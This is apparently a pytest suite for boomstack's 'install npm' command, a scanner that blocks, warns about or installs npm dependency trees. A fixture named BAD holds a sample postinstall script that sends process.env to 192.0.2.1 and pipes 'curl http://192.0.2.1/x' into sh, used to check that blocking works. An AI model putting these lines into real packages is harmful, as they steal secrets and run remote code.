"""``boomstack install npm``: from the command line to what is, or is not, in the project."""

import dataclasses
import functools
import json
from datetime import UTC, datetime
from urllib.parse import quote

import pytest
from click.testing import CliRunner

from boomstack import cli, commands
from boomstack.acquisition.fetch import FetchError, ResponseTooLarge
from boomstack.installers import npm as npm_installer
from boomstack.installers import npm_install
from boomstack.installers.gate import InstallError
from boomstack.installers.plan import InstallPlan
from boomstack.models import InstallExecution, PostCheck
from boomstack.plugins import store
from tests.conftest import FakeFetcher, StaticAdvisories
from tests.fixtures.npm_registry import (
    HAS_NPM,
    LocalRegistry,
    creates,
    files_below,
    home_variables,
    installed_folders,
    serving,
    write_project,
)
from tests.fixtures.npm_trees import read
from tests.unit.test_added_plugins import FOUND, plugin
from tests.unit.test_tree_report import scanned

needs_npm = pytest.mark.skipif(not HAS_NPM, reason="there is no npm")
NOW = datetime(2026, 12, 27, 12, 0, tzinfo=UTC)
# Harmless text that has the form of an attack: a script that would send the environment away.
BAD = {
    "scripts": {"postinstall": "node setup.js"},
    "files": {
        "setup.js": b"const http = require('http');\n"
        b"const data = Buffer.from(JSON.stringify(process.env)).toString('base64');\n"
        b"http.request({host: '192.0.2.1', path: '/' + data}).end();\n"
        b"require('child_process').exec('curl http://192.0.2.1/x | sh');\n"
    },
}


@pytest.fixture(autouse=True)
def no_ci_env(monkeypatch):
    monkeypatch.delenv("CI", raising=False)


@pytest.fixture
def run():
    def invoke(*arguments, **options):
        return CliRunner().invoke(cli.main, ["install", "npm", *arguments], **options)

    return invoke


@pytest.fixture
def project(tmp_path, monkeypatch):
    folder = write_project(tmp_path / "app", {"name": "app", "version": "1.0.0"})
    monkeypatch.chdir(folder)
    return folder


def events(audit_log) -> list[dict]:
    return [json.loads(line) for line in audit_log.read_text(encoding="ascii").splitlines()]


# With a real npm and real scans


def fetcher_for(registry: LocalRegistry) -> FakeFetcher:
    """The same registry for the scans, whose processes only get what is there now."""
    responses = {f"{registry.url}/{path}": data for path, data in registry.archives.items()}
    for name in registry.manifests:
        url = f"{registry.url}/{quote(name, safe='@')}"
        responses[url] = registry.answer(f"/{name}")
        if name in registry.too_large:
            responses[url] = ResponseTooLarge("too big")
            for version, entry in registry.manifests[name].items():
                responses[f"{url}/{version}"] = json.dumps(entry).encode()
    return FakeFetcher(responses)


@pytest.fixture
def npm(tmp_path, monkeypatch, project):
    """A registry on this machine for npm and the scans."""
    for name, value in home_variables(tmp_path / "home").items():
        monkeypatch.setenv(name, value)
    for name in ("NO_PROXY", "no_proxy"):
        monkeypatch.setenv(name, "127.0.0.1")
    # The real one has to use https.
    monkeypatch.setattr(npm_installer, "validate_registry_url", lambda url: url)
    load_config, scan_plan = commands.load_config, commands.scan_plan
    with serving(LocalRegistry()) as registry:

        def config(*args):
            return dataclasses.replace(load_config(*args), registry=registry.url)

        def scans(*args, **kwargs):
            outside = {"fetcher": fetcher_for(registry), "advisories": StaticAdvisories()}
            return scan_plan(*args, **outside, now=NOW, **kwargs)

        monkeypatch.setattr(commands, "load_config", config)
        monkeypatch.setattr(commands, "scan_plan", scans)
        monkeypatch.setattr(commands, "default_fetcher", lambda *args: fetcher_for(registry))
        yield registry


@needs_npm
def test_a_clean_tree_is_installed_once(run, npm, project, audit_log):
    npm.publish("helper", "1.0.0")
    npm.publish("native", "1.0.0", os=["aix"])
    optional = {"optionalDependencies": {"native": "1.0.0"}}
    npm.publish("app-lib", "1.0.0", dependencies={"helper": "^1.0.0"}, **optional)
    before = files_below(project)
    dry = run("app-lib")
    assert dry.exit_code == 0, dry.output
    assert files_below(project) == before
    assert "--execute would run npm install for 2 packages, each held to the hash" in dry.stdout
    note = "1 package for another system is in the lockfile, but was not scanned and is not"
    assert f"{note} installed on this one: native@1.0.0." in dry.stdout

    done = run("app-lib", "--execute", "--json")
    assert done.exit_code == 0, done.output
    assert installed_folders(project) == {"node_modules/app-lib", "node_modules/helper"}
    manifest = json.loads((project / "package.json").read_text(encoding="utf-8"))
    assert manifest["dependencies"] == {"app-lib": "1.0.0"}
    report = json.loads(done.stdout)
    assert (report["command"], report["package_manager"]) == ("install", "npm")
    assert report["decision"]["effective_action"] == "allow"
    assert (report["package"]["name"], report["package"]["version"]) == ("app-lib", "1.0.0")
    assert [found["name"] for found in report["dependencies"]] == ["helper"]
    assert (report["for_other_systems"], report["conflicts"]) == (["native@1.0.0"], None)
    install = report["install"]
    assert (install["post_check"]["status"], install["unscanned_packages"]) == ("passed", 0)
    assert install["post_check"]["lock_version"] == "1.0.0"
    assert install["post_check"]["lock_integrity"] == report["package"]["integrity"]
    assert install["requirements"][0] == f"app-lib@1.0.0 {report['package']['integrity']}"
    assert (install["scripts"], install["installer"]) == (
        "ignored",
        f"npm {install['npm_version']}",
    )
    assert [line for line in done.stderr.splitlines() if line.strip()] == [
        "Asking npm what app-lib@latest needs ...",
        "Scanning 2 packages ...",
        "Installing 2 packages ...",
    ]

    after = files_below(project)
    again = run("app-lib", "--execute", "--json")
    report = json.loads(again.stdout)
    assert (again.exit_code, report["install"]) == (0, None)
    assert "Nothing was installed: everything was installed before." in report["limitations"]
    assert files_below(project) == after
    first, second, third = (event["install"] for event in events(audit_log))
    assert (first["attempted"], second["attempted"], third) == (False, True, None)


def check_too_large_entry(run, registry, project) -> None:
    """A dependency whose history cannot be read needs a yes, and its code is judged as ever."""
    registry.publish("large", "1.0.0")
    registry.publish("app-lib", "1.0.0", dependencies={"large": "1.0.0"})
    registry.too_large.add("large")
    before = files_below(project)
    refused = run("app-lib", "--execute", "--json")
    assert refused.exit_code == 3, refused.output
    assert files_below(project) == before
    report = json.loads(refused.stdout)
    [large] = report["dependencies"]
    assert (large["name"], large["decision"]["action"]) == ("large", "warn")
    [reason] = large["risk"]["incomplete_reasons"]
    assert reason.endswith("its history was not read")

    done = run("app-lib", "--execute", "--yes-warn", "--json")
    assert done.exit_code == 0, done.output
    assert installed_folders(project) == {"node_modules/app-lib", "node_modules/large"}

    registry.publish("large", "1.0.1", BAD["files"], scripts=BAD["scripts"])
    registry.publish("app-lib", "1.0.1", dependencies={"large": "1.0.1"})
    blocked = run("app-lib@1.0.1", "--execute", "--yes-warn")
    assert blocked.exit_code == 4, blocked.output


@needs_npm
def test_a_dependency_with_too_large_an_entry_needs_a_yes(run, npm, project):
    check_too_large_entry(run, npm, project)


def check_added_plugin(run, registry, project, tmp_path, plugin_folder) -> None:
    """A plugin of the user that warns about a dependency only stops the install of the tree."""
    registry.publish("helper", "1.0.0")
    registry.publish("app-lib", "1.0.0", dependencies={"helper": "1.0.0"})
    body = f"if context.identity.name == 'helper':\n    yield {FOUND}"
    store.add(plugin(tmp_path, body), plugin_folder)
    before = files_below(project)
    done = run("app-lib", "--execute", "--json")
    assert done.exit_code == 3, done.output
    assert files_below(project) == before
    decision = json.loads(done.stdout)["decision"]
    assert (decision["action"], decision["decided_by"]["name"]) == ("warn", "helper")
    store.remove("my-check", plugin_folder)
    assert run("app-lib", "--execute").exit_code == 0


@needs_npm
def test_an_added_plugin_checks_the_dependencies_too(run, npm, project, tmp_path, plugin_folder):
    check_added_plugin(run, npm, project, tmp_path, plugin_folder)


@needs_npm
def test_one_blocked_dependency_stops_the_install(run, npm, project):
    npm.publish("bad", "1.0.0", BAD["files"], scripts=BAD["scripts"])
    npm.publish("helper", "1.0.0", dependencies={"bad": "1.0.0"})
    npm.publish("app-lib", "1.0.0", dependencies={"helper": "1.0.0"})
    before = files_below(project)
    done = run("app-lib", "--execute", "--yes-warn", "--json")
    assert done.exit_code == 4, done.output
    assert files_below(project) == before
    decision = json.loads(done.stdout)["decision"]
    assert (decision["action"], decision["decided_by"]["name"]) == ("block", "bad")


@needs_npm
def test_a_file_that_changes_while_the_scan_runs_is_not_installed(run, npm, project, monkeypatch):
    monkeypatch.setitem(npm_installer._OWN_SETTINGS, "fetch_retries", "0")  # to save time
    npm.publish("helper", "1.0.0")
    npm.publish("app-lib", "1.0.0", dependencies={"helper": "1.0.0"})
    scan_plan, before = commands.scan_plan, files_below(project)

    def exchanged(*args, **kwargs):
        scans = scan_plan(*args, **kwargs)
        npm.publish("helper", "1.0.0", {"new.js": b"1"})
        return scans

    monkeypatch.setattr(commands, "scan_plan", exchanged)
    done = run("app-lib", "--execute")
    assert done.exit_code == 5, done.output
    assert "another file than the one that was scanned" in done.stdout
    assert (project / "package.json").read_bytes() == before["package.json"]
    assert not (project / "package-lock.json").exists()


@needs_npm
def test_the_hash_of_a_lockfile_has_to_be_that_of_the_registry(run, npm, project):
    """A project can bring a lockfile. npm would believe its hash and refuse the real file, but the
    file with that hash can still be in npm's cache."""
    npm.publish("helper", "1.0.0")
    npm.publish("app-lib", "1.0.0", dependencies={"helper": "1.0.0"})
    assert run("app-lib", "--execute").exit_code == 0
    npm.publish("helper", "1.0.0", {"new.js": b"1"})
    (project / "node_modules").rename(project.parent / "elsewhere")
    done = run("app-lib", "--execute", "--yes-warn", "--json")
    assert done.exit_code != 0
    assert not (project / "node_modules").exists()
    [helper] = [f for f in json.loads(done.stdout)["dependencies"] if f["name"] == "helper"]
    assert "the registry has another hash" in helper["risk"]["incomplete_reasons"][0]


@needs_npm
def test_settings_of_the_project_and_the_person_are_not_used(run, npm, project, tmp_path):
    ran = tmp_path / "ran"
    npm.publish("@team/lib", "1.0.0", scripts={"postinstall": "node setup.js"})
    with serving(LocalRegistry()) as other:
        lines = [f"registry={other.url}/", f"@team:registry={other.url}/", "ignore-scripts=false"]
        for folder in (project, tmp_path / "home"):
            (folder / ".npmrc").write_text("\n".join(lines), encoding="utf-8")
        write_project(project, {"name": "app", "scripts": {"prepare": creates(ran)}})
        done = run("@team/lib", "--execute", "--yes-warn")
        assert other.requests == []
    assert done.exit_code == 0, done.output
    assert f"The .npmrc of this project is not used: everything comes from {npm.url}." in (
        done.stderr
    )
    assert installed_folders(project) == {"node_modules/@team/lib"}
    assert not ran.exists()


@needs_npm
@pytest.mark.parametrize(
    ("package", "exit_code", "message"),
    [
        ("no-such-lib", 2, "no-such-lib"),
        ("app-lib@9.9.9", 2, "9.9.9"),
        ("app-lib@next", 2, "next"),
        ("app-lib", 5, "npm found no way to install app-lib@latest"),
    ],
)
def test_only_a_name_that_does_not_exist_is_a_usage_error(
    run, npm, project, audit_log, package, exit_code, message
):
    npm.publish("app-lib", "1.0.0", dependencies={"gone": "1.0.0"})
    done = run(package)
    assert (done.exit_code, done.stdout) == (exit_code, "")
    assert message in done.stderr.splitlines()[-1]
    [event] = events(audit_log)
    assert (event["exit_code"], event["package_manager"]) == (exit_code, "npm")


# With a made-up plan, scans and npm


@pytest.fixture
def world(monkeypatch, project):
    """What the outside says. Tests replace parts of it; npm counts how often it installs."""

    class World:
        scans = (scanned("app"),)
        installs = 0

    def install(*args, **kwargs):
        World.installs += 1
        raise OSError(2, "private-diagnostic-text")

    def plan(*args, **kwargs):
        made = read({}, project)
        packages = tuple(scan.package for scan in World.scans)
        tree = dataclasses.replace(made.tree, before=npm_install.read_project(project))
        if not packages:
            tree = dataclasses.replace(tree, manifest=tree.before["package.json"])
            tree = dataclasses.replace(tree, before={**tree.before, "package-lock.json": b"{}"})
        plan = InstallPlan(packages, (), "npm 11.0.0")
        return dataclasses.replace(made, install=plan, tree=tree, places={})

    monkeypatch.setattr(commands, "find_npm", lambda *args: None)
    monkeypatch.setattr(commands, "plan_npm_install", plan)
    monkeypatch.setattr(commands, "scan_plan", lambda *args, **kwargs: World.scans)
    monkeypatch.setattr(npm_install, "run_captured", install)
    monkeypatch.setattr(npm_install, "requirement", lambda package: package.name)
    # The plan is made up, so the project would not agree with it.
    monkeypatch.setattr(
        npm_install.NpmInstaller,
        "_look_again",
        lambda self: npm_install.look_at(self.project, self.plan),
    )
    return World


WARN = functools.partial(scanned, action="warn", score=0.5)


def test_an_allow_is_installed_only_with_execute(run, world):
    done = run("app")
    assert (done.exit_code, world.installs) == (0, 0)
    text = "Re-run with --execute to install only the files that were scanned, with scripts"
    assert text in done.stdout
    assert (run("app", "--execute").exit_code, world.installs) == (5, 1)


def test_a_block_is_never_installed(run, world):
    world.scans = (scanned("app"), scanned("bad", "block", 0.9))
    for options in (["--execute"], ["--execute", "--yes-warn"], []):
        assert run("app", *options).exit_code == 4
    assert world.installs == 0


@pytest.mark.parametrize(
    ("options", "exit_code", "installs"),
    [
        ([], 3, 0),
        (["--yes-warn"], 3, 0),
        (["--execute"], 3, 0),  # nobody is there to ask
        (["--execute", "--yes-warn"], 5, 1),
        (["--execute", "--yes-warn", "--ci"], 3, 0),
    ],
)
def test_a_warn_needs_a_yes(run, world, options, exit_code, installs):
    world.scans = (scanned("app"), WARN("odd"))
    assert (run("app", *options).exit_code, world.installs) == (exit_code, installs)


def test_nobody_is_asked_about_a_file_that_was_not_checked(run, world, monkeypatch):
    monkeypatch.setattr(commands, "_interactive", lambda: True)
    world.scans = (scanned("app"), WARN("odd", package=None))
    done = run("app", "--execute", input="y\n")
    assert (done.exit_code, world.installs) == (5, 0)
    assert "Install anyway?" not in done.stderr
    assert "was not checked for odd@1.0" in done.stdout


def test_nothing_to_install_is_no_reason_to_run_npm(run, world):
    world.scans = ()
    done = run("app", "--execute")
    assert (done.exit_code, world.installs) == (0, 0)
    assert "Nothing was installed: everything was installed before." in done.stdout
    assert "Scanning" not in done.stderr


@pytest.mark.parametrize(
    ("package", "message"),
    [
        ("./app-1.0.0.tgz", "use `boomstack scan` for a local file"),
        ("app@^1", "version ranges are not resolved"),
        ("https://192.0.2.1/app.tgz", "registry packages"),
        ("-g", "No such option"),
        ("", "empty"),
        ("a b", "not a valid npm package name"),
        ("app\nother", "line break"),
    ],
)
def test_only_one_package_can_be_named(run, world, monkeypatch, package, message):
    monkeypatch.setattr(commands, "plan_npm_install", _must_not_run)
    done = run(package, "--execute")
    assert (done.exit_code, done.stdout) == (2, "")
    assert message in done.stderr


def _must_not_run(*args, **kwargs):
    raise AssertionError("npm was asked")


@pytest.mark.parametrize("options", [[], ["--execute"]])
def test_no_project_or_npm_fails_before_the_scan(run, world, project, monkeypatch, options):
    monkeypatch.setattr(commands, "plan_npm_install", _must_not_run)
    monkeypatch.setattr(commands, "find_npm", npm_installer.find_npm)
    monkeypatch.setenv("PATH", str(project))
    done = run("app", *options)
    assert (done.exit_code, done.stdout) == (5, "")
    assert "npm was not found on PATH" in done.stderr
    (project / "package.json").unlink()
    done = run("app", *options)
    assert (done.exit_code, done.stdout) == (2, "")
    assert "no package.json in" in done.stderr


def test_the_reason_of_npm_counts_if_the_registry_cannot_be_asked(run, world, monkeypatch):
    fetcher = FakeFetcher({"https://registry.npmjs.org/app": FetchError("no connection")})
    monkeypatch.setattr(commands, "default_fetcher", lambda *args: fetcher)
    for kind, exit_code, asked in (("usage", 2, 0), ("tool", 5, 1)):

        def fail(*args, kind=kind, **kwargs):
            raise InstallError("npm's own reason", kind)

        monkeypatch.setattr(commands, "plan_npm_install", fail)
        done = run("app")
        assert (done.exit_code, len(fetcher.requests)) == (exit_code, asked)
        assert "boomstack: npm's own reason" in done.stderr


@pytest.mark.parametrize("execute", [True, False])
@pytest.mark.parametrize(
    ("error", "exit_code", "message"),
    [
        (InstallError("npm found no way", "tool"), 5, "boomstack: npm found no way"),
        (RuntimeError("a bug"), 1, "internal error: RuntimeError: a bug"),
        (KeyboardInterrupt(), 1, "interrupted; nothing was installed"),
    ],
)
def test_a_run_without_a_report_leaves_an_event(
    run, world, monkeypatch, audit_log, error, exit_code, message, execute
):
    def fail(*args, **kwargs):
        raise error

    monkeypatch.setattr(commands, "scan_plan", fail)
    done = run("app", *(["--execute"] if execute else []))
    assert (done.exit_code, done.stdout) == (exit_code, "")
    assert message in done.stderr
    [event] = events(audit_log)
    assert (event["exit_code"], event["package_manager"]) == (exit_code, "npm")


def test_an_interrupted_install_is_audited_and_undone(run, world, project, monkeypatch, audit_log):
    def interrupted(*args, **kwargs):
        assert (project / "package-lock.json").exists()
        raise KeyboardInterrupt

    before = files_below(project)
    monkeypatch.setattr(npm_install, "run_captured", interrupted)
    done = run("app", "--execute")
    assert (done.exit_code, done.stdout) == (1, "")
    assert "interrupted; the install may be incomplete" in done.stderr
    assert files_below(project) == before
    [event] = events(audit_log)
    assert (event["command"], event["error"]) == ("install", "KeyboardInterrupt")


def test_the_audit_event_keeps_no_install_diagnostics(run, world, audit_log):
    done = run("app", "--execute", "--json")
    # The report explains the failure; the log keeps only what happened.
    assert "private-diagnostic-text" in json.loads(done.stdout)["install"]["detail"]
    line = audit_log.read_text(encoding="ascii")
    assert "private-diagnostic-text" not in line
    event = json.loads(line)
    assert "detail" not in event["install"]
    assert "detail" not in event["install"]["post_check"]
    assert (event["install"]["exit_code"], event["exit_code"]) == (None, 5)


@pytest.fixture
def installs(world, monkeypatch):
    """An npm that did what it should, for what follows an install."""
    check = PostCheck("passed", detail="in place")
    done = InstallExecution(True, ("npm", "install"), 0, post_check=check)
    monkeypatch.setattr(npm_install.NpmInstaller, "install", lambda self: done)


def test_an_install_without_an_audit_trail_does_not_report_success(
    run, installs, tmp_path, monkeypatch
):
    blocker = tmp_path / "not-a-folder"
    blocker.write_bytes(b"")
    monkeypatch.setattr("boomstack.audit.default_log_path", lambda: blocker / "events.log")
    done = run("app", "--execute", "--json")
    assert (done.exit_code, json.loads(done.stdout)["exit_code"]) == (1, 1)


def test_an_unwritable_report_file_after_an_install_keeps_the_exit_code(
    run, installs, tmp_path, audit_log
):
    out = tmp_path / "missing-dir" / "report.json"
    done = run("app", "--execute", "--json-out", str(out))
    assert done.exit_code == 0
    assert "cannot write" in done.stderr
    assert "Install:   ran " in done.stdout
    [event] = events(audit_log)
    assert event["exit_code"] == 0


def test_a_report_file_that_cannot_be_written_is_audited(run, world, audit_log, tmp_path):
    done = run("app", "--ci", "--json-out", str(tmp_path / "missing" / "report.json"))
    assert (done.exit_code, done.stdout) == (2, "")
    [event] = events(audit_log)
    assert (event["mode"], event["exit_code"]) == ("ci", 2)
    assert (event["error"], event["target"]["text"]) == ("FileNotFoundError", "app")


def test_npm_has_the_time_that_the_configuration_gives_it(run, world, monkeypatch, tmp_path):
    given = []
    plan = commands.plan_npm_install

    def record(*args, timeout_s, **kwargs):
        given.append(timeout_s)
        return plan(*args)

    monkeypatch.setattr(commands, "plan_npm_install", record)
    config = tmp_path / "config.toml"
    config.write_text("[limits]\nnpm_install_timeout_s = 7\n", encoding="utf-8")
    assert run("app", "--config", str(config)).exit_code == 0
    assert given == [7]
